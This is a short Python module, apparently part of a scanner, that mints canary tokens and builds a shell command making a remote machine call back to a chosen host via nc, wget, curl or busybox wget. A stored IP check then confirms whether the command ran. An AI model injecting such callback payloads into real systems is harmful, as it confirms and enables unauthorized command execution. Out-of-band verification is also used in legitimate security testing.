import secrets, time, socket, asyncio
from . import common

POOL = {}

def mint(ip):
    t = secrets.token_hex(16)
    POOL[t] = {"ip": ip, "t": time.time()}
    return t

def udp(token, host, port=52777):
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        s.settimeout(1.5)
        s.sendto(f"V4 {token}\n".encode(), (host, port))
        s.close()
    except Exception:
        pass

def payload(token, host):
    url = f"http://{host}/k/{token}"
    return (
        f"printf 'V4 {token}\\n' | nc -u -w1 {host} 52777 >/dev/null 2>&1; "
        f"wget -qO- '{url}' >/dev/null 2>&1 || "
        f"curl -s -m 6 '{url}' >/dev/null 2>&1 || "
        f"busybox wget -qO- '{url}' >/dev/null 2>&1"
    )

async def check(token, ip, secs=22):
    ok = await common.wait_canary(token, secs)
    if ok:
        with common.conn() as c:
            r = c.execute("SELECT canary_ip FROM tried WHERE canary=?", (token,)).fetchone()
        same = bool(r and r["canary_ip"] == ip)
        return ok, same
    return False, False
